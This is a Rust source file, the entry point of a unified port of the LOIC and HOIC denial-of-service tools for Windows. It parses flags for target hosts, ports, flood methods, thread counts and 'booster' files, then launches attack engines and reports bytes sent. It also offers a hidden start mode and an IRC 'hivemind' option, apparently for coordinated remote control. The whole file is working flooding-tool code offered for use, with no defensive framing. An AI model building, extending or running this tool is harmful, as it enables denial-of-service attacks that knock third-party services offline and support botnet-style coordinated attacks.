#![windows_subsystem = "windows"]

//! LOIC + HOIC Unified — one 64-bit native Windows program.
//!
//! GUI mode opens a single unified shell hosting both the original LOIC
//! WinForms-style view and the HOIC 2.1.003 view, swapped via the Mode menu
//! (or F2). Headless mode routes LOIC-style flags to the LOIC engine and
//! HOIC-style flags (--url / --booster / --power) to the HOIC engine.

mod common;
mod hoic;
mod loic;
mod shell;
mod win32;

use std::io::Write;
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::Arc;
use std::time::{Duration, Instant};

use common::parse_int_range;
use hoic::booster::Booster;
use hoic::engine::{AttackController as HoicAttack, TargetSpec};
use loic::engine::{AttackController as LoicAttack, Config, Protocol};

struct Cli {
    hidden: bool,
    hive: bool,
    irc_server: String,
    irc_port: String,
    irc_channel: String,
    headless: bool,
    help: bool,
    json_output: bool,
    csv_output: bool,
    quiet: bool,
    config: Config,
    duration_ms: u64,
}

impl Default for Cli {
    fn default() -> Self {
        Cli {
            hidden: false,
            hive: false,
            irc_server: String::new(),
            irc_port: String::new(),
            irc_channel: String::new(),
            headless: false,
            help: false,
            json_output: false,
            csv_output: false,
            quiet: false,
            config: Config::default(),
            duration_ms: 0,
        }
    }
}

fn print_usage() {
    let usage = r#"LOIC + HOIC Unified (loic-hoic) - 64-bit native Rust port

One program, both cannons. The unified window starts in the LOIC view;
the Mode menu (or F2) switches between LOIC and HOIC in the same window.

GUI mode:
  loic-hoic                              unified window (LOIC view)
  loic-hoic --mode hoic                  unified window starting in HOIC view
  loic-hoic /hidden [--mode hoic]        LOIC hidden start
  loic-hoic /hivemind <server> [port=6667] [channel=#loic]

Headless LOIC (--headless with LOIC flags):
  loic-hoic --headless --target <ip|host> --port <n>
            --method <tcp|udp|http|slowloic|recoil|icmp>
            [--threads <n>] [--time <seconds>] [--subsite </path>] [--message <text>]
            [--wait] [--random] [--get] [--gzip] [--speed <0..50>] [--socks <n>]
            [--timeout <n>] [--tls] [--ipv6] [--rate-limit <req/s>] [--ramp-up <ms>]
            [--jitter <ms>] [--header "Name: value"] [--payload-size <bytes>]
            [--output] [--dns-refresh <seconds>] [--quiet]

  LOIC fork feature flags: --tls (WinHTTP HTTPS), --ipv6, --rate-limit,
  --ramp-up, --jitter, --header (repeatable), --payload-size, --output.

Headless HOIC (--headless with HOIC flags):
  loic-hoic --headless --url <http://host:port/path> [--url ...]
            [--power low|medium|high] [--threads <n>] [--booster <file.hoic>]
            [--time <seconds>] [--output <file.json>] [--quiet]

  loic-hoic --list-boosters              list discovered .hoic booster files
  loic-hoic --help                       show this help

Headless mode auto-detects HOIC when --url/--booster/--power/--list-boosters
is present, otherwise runs LOIC. Force it with --mode loic|hoic.
"#;
    let _ = std::io::stderr().write_all(usage.as_bytes());
}

fn parse_loic_cli(args: &[String]) -> Cli {
    let mut cli = Cli::default();
    let mut i = 0;
    let mut next = |i: &mut usize| -> String {
        *i += 1;
        args.get(*i).cloned().unwrap_or_default()
    };
    while i < args.len() {
        let a = args[i].clone();
        let lower = a.to_ascii_lowercase();
        match lower.as_str() {
            "/hidden" | "--hidden" => cli.hidden = true,
            "/hivemind" | "--hivemind" => {
                cli.hive = true;
                if i + 1 < args.len() && !args[i + 1].starts_with('/') && !args[i + 1].starts_with("--") {
                    cli.irc_server = next(&mut i);
                    if i + 1 < args.len() {
                        let maybe = &args[i + 1];
                        if let Some(v) = maybe.strip_prefix("port=") {
                            cli.irc_port = v.to_string();
                            i += 1;
                        }
                    }
                    if i + 1 < args.len() {
                        let maybe = &args[i + 1];
                        if let Some(v) = maybe.strip_prefix("channel=") {
                            cli.irc_channel = v.to_string();
                            i += 1;
                        }
                    }
                }
            }
            "--headless" | "--cli" => cli.headless = true,
            "--help" | "-h" | "/?" => cli.help = true,
            "--quiet" | "-q" => cli.quiet = true,
            "--json" => cli.json_output = true,
            "--csv" => cli.csv_output = true,
            "--wait" => cli.config.wait_reply = true,
            "--random" => {
                cli.config.random_sub = true;
                cli.config.random_msg = true;
            }
            "--get" => cli.config.use_get = true,
            "--gzip" => cli.config.gzip = true,
            "--tls" => cli.config.tls = true,
            "--ipv6" => cli.config.ipv6 = true,
            "--mode" => {
                let _ = next(&mut i);
            }
            "--target" | "-t" => {
                let v = next(&mut i);
                if let Ok(ip) = v.parse::<std::net::IpAddr>() {
                    cli.config.target_ip = ip.to_string();
                } else {
                    cli.config.target_host = v;
                }
            }
            "--host" => {
                cli.config.target_host = next(&mut i);
            }
            "--ip" => {
                cli.config.target_ip = next(&mut i);
            }
            "--port" | "-p" => {
                let v = next(&mut i);
                if let Some(n) = parse_int_range(&v, 0, 65535) {
                    cli.config.port = n as u16;
                }
            }
            "--method" | "-m" => {
                let v = next(&mut i);
                let p = Protocol::parse(&v);
                if p != Protocol::None {
                    cli.config.protocol = p;
                }
            }
            "--threads" | "-c" => {
                let v = next(&mut i);
                if let Some(n) = parse_int_range(&v, 1, 100000) {
                    cli.config.threads = n as usize;
                }
            }
            "--time" | "-d" | "--duration" => {
                let v = next(&mut i);
                cli.duration_ms = v.parse::<u64>().unwrap_or(0).saturating_mul(1000);
                cli.config.duration_ms = cli.duration_ms;
            }
            "--subsite" | "-s" => cli.config.subsite = next(&mut i),
            "--message" | "-M" => cli.config.data = next(&mut i),
            "--speed" => {
                let v = next(&mut i);
                if let Some(n) = parse_int_range(&v, 0, 50) {
                    cli.config.delay = n;
                }
            }
            "--socks" => {
                let v = next(&mut i);
                if let Some(n) = parse_int_range(&v, 1, 100000) {
                    cli.config.socks_per_thread = n as usize;
                }
            }
            "--timeout" => {
                let v = next(&mut i);
                if let Some(n) = parse_int_range(&v, 1, 999) {
                    cli.config.timeout = n as u32;
                }
            }
            "--rate-limit" => {
                let v = next(&mut i);
                cli.config.rate_limit = v.parse::<u32>().unwrap_or(0);
            }
            "--ramp-up" => {
                let v = next(&mut i);
                cli.config.ramp_up_ms = v.parse::<u64>().unwrap_or(0);
            }
            "--jitter" => {
                let v = next(&mut i);
                cli.config.jitter_ms = v.parse::<u64>().unwrap_or(0);
            }
            "--payload-size" => {
                let v = next(&mut i);
                cli.config.payload_size = v.parse::<usize>().unwrap_or(0);
            }
            "--header" | "-H" => {
                let v = next(&mut i);
                if !v.is_empty() {
                    cli.config.extra_headers.push(v);
                }
            }
            "--output" | "-o" => {
                cli.json_output = true;
            }
            "--dns-refresh" => {
                let _ = next(&mut i);
            }
            _ => {
                if !a.starts_with('-')
                    && !a.starts_with('/')
                    && cli.config.target_host.is_empty()
                    && cli.config.target_ip.is_empty()
                {
                    if let Ok(ip) = a.parse::<std::net::IpAddr>() {
                        cli.config.target_ip = ip.to_string();
                    } else {
                        cli.config.target_host = a;
                    }
                }
            }
        }
        i += 1;
    }
    cli
}

fn resolve_host_ip(cfg: &mut Config) {
    if cfg.target_ip.is_empty() && !cfg.target_host.is_empty() {
        use std::net::ToSocketAddrs;
        if let Ok(iter) = (cfg.target_host.as_str(), cfg.port).to_socket_addrs() {
            let all: Vec<_> = iter.collect();
            let pick = all
                .iter()
                .find(|a| if cfg.ipv6 { a.is_ipv6() } else { a.is_ipv4() })
                .or_else(|| all.first());
            if let Some(a) = pick {
                cfg.target_ip = a.ip().to_string();
            }
        }
    }
    if cfg.target_host.is_empty() && !cfg.target_ip.is_empty() {
        cfg.target_host = cfg.target_ip.clone();
    }
}

fn run_loic_headless(cli: &mut Cli) -> i32 {
    if cli.config.target_ip.is_empty() && cli.config.target_host.is_empty() {
        let _ = std::io::stderr().write_all(b"error: --target required for LOIC headless mode\n");
        return 2;
    }
    resolve_host_ip(&mut cli.config);
    let duration_ms = if cli.duration_ms > 0 { cli.duration_ms } else { 30_000 };
    cli.config.duration_ms = duration_ms;
    let mut attack = LoicAttack::start(cli.config.clone());
    let started = Instant::now();
    let total = Duration::from_millis(duration_ms);
    let mut last_print = Instant::now() - Duration::from_secs(1);
    while started.elapsed() < total {
        std::thread::sleep(Duration::from_millis(100));
        if cli.quiet {
            continue;
        }
        if last_print.elapsed() >= Duration::from_secs(1) {
            last_print = Instant::now();
            let s = attack.snapshot();
            let _ = std::io::stdout().write_all(
                format!(
                    "\r[{:>4}s] req={} dl={} fail={} sent={} recv={} idle={} conn={} reqing={} dling={}",
                    started.elapsed().as_secs(),
                    s.requested,
                    s.downloaded,
                    s.failed,
                    s.bytes_sent,
                    s.bytes_received,
                    s.idle,
                    s.connecting,
                    s.requesting,
                    s.downloading
                )
                .as_bytes(),
            );
            let _ = std::io::stdout().flush();
        }
    }
    attack.stop();
    let s = attack.snapshot();
    if !cli.quiet {
        let _ = std::io::stdout().write_all(
            format!(
                "\nDone in {:.2}s: requested={} downloaded={} failed={} bytes_sent={} bytes_received={}\n",
                started.elapsed().as_secs_f64(),
                s.requested,
                s.downloaded,
                s.failed,
                s.bytes_sent,
                s.bytes_received
            )
            .as_bytes(),
        );
    }
    let summary = format!(
        "{{\"mode\":\"loic\",\"target\":\"{}\",\"port\":{},\"method\":\"{}\",\"threads\":{},\"duration_ms\":{},\"requested\":{},\"downloaded\":{},\"failed\":{},\"bytes_sent\":{},\"bytes_received\":{}}}",
        if cli.config.target_host.is_empty() { &cli.config.target_ip } else { &cli.config.target_host },
        cli.config.port,
        cli.config.protocol.label(),
        cli.config.threads,
        duration_ms,
        s.requested,
        s.downloaded,
        s.failed,
        s.bytes_sent,
        s.bytes_received
    );
    if let Ok(path) = std::env::var("LOIC_OUTPUT") {
        let _ = std::fs::write(path, &summary);
    }
    if cli.json_output || cli.csv_output {
        let _ = std::io::stdout().write_all(summary.as_bytes());
        let _ = std::io::stdout().write_all(b"\n");
    }
    0
}

// ---- HOIC headless ---------------------------------------------------------

fn parse_power(s: &str) -> i32 {
    match s.trim().to_ascii_lowercase().as_str() {
        "low" | "0" => 0,
        "medium" | "med" | "1" => 1,
        "high" | "2" => 2,
        _ => 0,
    }
}

fn parse_booster_arg(spec: &str) -> Option<Booster> {
    let trimmed = spec.trim();
    if trimmed.is_empty() {
        return None;
    }
    let p = std::path::Path::new(trimmed);
    if p.is_file() {
        if let Ok(text) = std::fs::read_to_string(p) {
            let name = p
                .file_name()
                .and_then(|n| n.to_str())
                .unwrap_or(trimmed)
                .to_string();
            return Some(Booster::parse(&name, &text));
        }
    }
    hoic::gui::load_booster(trimmed)
}

fn run_hoic_headless(args: &[String]) -> i32 {
    let mut urls: Vec<String> = Vec::new();
    let mut power = 0i32;
    let mut threads: usize = 2;
    let mut booster_arg = String::new();
    let mut time_secs: u64 = 10;
    let mut quiet = false;
    let mut output_path: Option<String> = None;
    let mut i = 0;
    while i < args.len() {
        let a = args[i].as_str();
        let low = a.to_ascii_lowercase();
        let next = |i: &mut usize| -> String {
            *i += 1;
            args.get(*i).cloned().unwrap_or_default()
        };
        match low.as_str() {
            "--url" | "-u" => {
                let v = next(&mut i);
                if !v.is_empty() {
                    urls.push(v);
                }
            }
            "--power" => power = parse_power(&next(&mut i)),
            "--threads" | "-c" | "-t" => {
                threads = next(&mut i).parse::<usize>().unwrap_or(2).clamp(1, 512);
            }
            "--booster" | "-b" => booster_arg = next(&mut i),
            "--time" | "-d" => {
                time_secs = next(&mut i).parse::<u64>().unwrap_or(10).max(1);
            }
            "--output" | "-o" => output_path = Some(next(&mut i)),
            "--quiet" | "-q" => quiet = true,
            "--headless" | "--cli" | "--mode" => {
                if low == "--mode" {
                    let _ = next(&mut i);
                }
            }
            _ => {
                if a.starts_with("http://") || a.starts_with("https://") {
                    urls.push(a.to_string());
                }
            }
        }
        i += 1;
    }
    if urls.is_empty() {
        let _ = std::io::stderr().write_all(b"error: at least one --url is required for HOIC headless mode\n");
        return 2;
    }
    let boosters: Vec<Option<Booster>> = urls.iter().map(|_| parse_booster_arg(&booster_arg)).collect();
    let specs: Vec<TargetSpec> = urls
        .iter()
        .map(|u| TargetSpec {
            url: u.clone(),
            power,
            booster: booster_arg.clone(),
        })
        .collect();
    let total = Arc::new(AtomicU64::new(0));
    let mut attack = HoicAttack::start(specs, boosters, threads, total.clone());
    let started = Instant::now();
    let dur = Duration::from_secs(time_secs);
    let mut last_print = Instant::now() - Duration::from_secs(1);
    while started.elapsed() < dur {
        std::thread::sleep(Duration::from_millis(100));
        if !quiet && last_print.elapsed() >= Duration::from_secs(1) {
            last_print = Instant::now();
            let _ = std::io::stdout().write_all(
                format!(
                    "\r[{:>4}s] targets={} threads={} bytes_sent={}",
                    started.elapsed().as_secs(),
                    urls.len(),
                    threads,
                    total.load(Ordering::Relaxed)
                )
                .as_bytes(),
            );
            let _ = std::io::stdout().flush();
        }
    }
    attack.stop();
    let bytes = total.load(Ordering::Relaxed);
    if !quiet {
        let _ = std::io::stdout().write_all(
            format!(
                "\nDone in {:.2}s: targets={} threads={} bytes_sent={}\n",
                started.elapsed().as_secs_f64(),
                urls.len(),
                threads,
                bytes
            )
            .as_bytes(),
        );
    }
    let summary = format!(
        "{{\"mode\":\"hoic\",\"targets\":{},\"threads\":{},\"power\":\"{}\",\"duration_ms\":{},\"bytes_sent\":{}}}",
        urls.len(),
        threads,
        match power {
            0 => "low",
            1 => "medium",
            _ => "high",
        },
        dur.as_millis(),
        bytes
    );
    if let Some(path) = output_path {
        let _ = std::fs::write(path, &summary);
    }
    if let Ok(path) = std::env::var("HOIC_OUTPUT") {
        let _ = std::fs::write(path, &summary);
    }
    0
}

// ---- Unified GUI shell -----------------------------------------------------

fn run_gui(cli: &Cli, start_hoic: bool) -> i32 {
    let loic_win = match loic::gui::create(
        cli.hidden,
        cli.hive,
        &cli.irc_server,
        &cli.irc_port,
        &cli.irc_channel,
    ) {
        Some(w) => w,
        None => return 0, // EULA declined / window creation failed
    };
    let hoic_win = match hoic::gui::create() {
        Some(w) => w,
        None => return 1,
    };
    shell::register(loic_win.hwnd, hoic_win.hwnd, start_hoic);
    unsafe {
        if start_hoic {
            win32::ShowWindow(hoic_win.hwnd, win32::SW_SHOW);
            win32::InvalidateRect(hoic_win.hwnd, std::ptr::null(), 1);
            win32::UpdateWindow(hoic_win.hwnd);
            win32::SetForegroundWindow(hoic_win.hwnd);
        } else {
            win32::ShowWindow(
                loic_win.hwnd,
                if cli.hidden { win32::SW_MINIMIZE } else { win32::SW_SHOW },
            );
            win32::InvalidateRect(loic_win.hwnd, std::ptr::null(), 1);
            win32::UpdateWindow(loic_win.hwnd);
            if !cli.hidden {
                win32::SetForegroundWindow(loic_win.hwnd);
            }
        }
    }
    let mut msg: win32::MSG = unsafe { std::mem::zeroed() };
    while unsafe { win32::GetMessageW(&mut msg, 0, 0, 0) } > 0 {
        unsafe {
            win32::TranslateMessage(&msg);
            win32::DispatchMessageW(&msg);
        }
    }
    drop(hoic_win);
    drop(loic_win);
    0
}

fn arg_value(args: &[String], flag: &str) -> Option<String> {
    let mut i = 0;
    while i < args.len() {
        if args[i].eq_ignore_ascii_case(flag) {
            return args.get(i + 1).cloned();
        }
        i += 1;
    }
    None
}

fn main() {
    let args: Vec<String> = std::env::args().skip(1).collect();
    let lower: Vec<String> = args.iter().map(|a| a.to_ascii_lowercase()).collect();
    let has = |names: &[&str]| lower.iter().any(|a| names.iter().any(|n| a == n));

    let help = has(&["--help", "-h", "/?"]);
    let headless = has(&["--headless", "--cli"]);
    let list_boosters = has(&["--list-boosters"]);
    if headless || help || list_boosters {
        unsafe {
            win32::AttachConsole(0xFFFF_FFFF);
        }
    }
    if help {
        print_usage();
        return;
    }
    if list_boosters {
        for b in hoic::gui::discover_boosters() {
            println!("{}", b);
        }
        return;
    }
    let mode_override = arg_value(&args, "--mode").map(|v| v.to_ascii_lowercase());
    let hoic_style = has(&["--url", "-u", "--booster", "-b", "--power", "--list-boosters"]);
    let loic_style = has(&[
        "--target",
        "--host",
        "--ip",
        "--method",
        "--port",
        "--subsite",
        "--message",
        "--speed",
        "--socks",
        "--wait",
        "--random",
        "--get",
        "--gzip",
        "--tls",
        "--ipv6",
        "--rate-limit",
        "--ramp-up",
        "--jitter",
        "--payload-size",
        "--header",
        "--dns-refresh",
        "/hidden",
        "--hidden",
        "/hivemind",
        "--hivemind",
    ]);
    let want_hoic = match mode_override.as_deref() {
        Some("hoic") => true,
        Some("loic") => false,
        _ => hoic_style && !loic_style,
    };

    if headless {
        if want_hoic {
            std::process::exit(run_hoic_headless(&args));
        }
        let mut cli = parse_loic_cli(&args);
        if cli.config.target_ip.is_empty()
            && cli.config.target_host.is_empty()
            && (hoic_style || mode_override.as_deref() == Some("hoic"))
        {
            std::process::exit(run_hoic_headless(&args));
        }
        std::process::exit(run_loic_headless(&mut cli));
    }

    let cli = parse_loic_cli(&args);
    std::process::exit(run_gui(&cli, want_hoic));
}
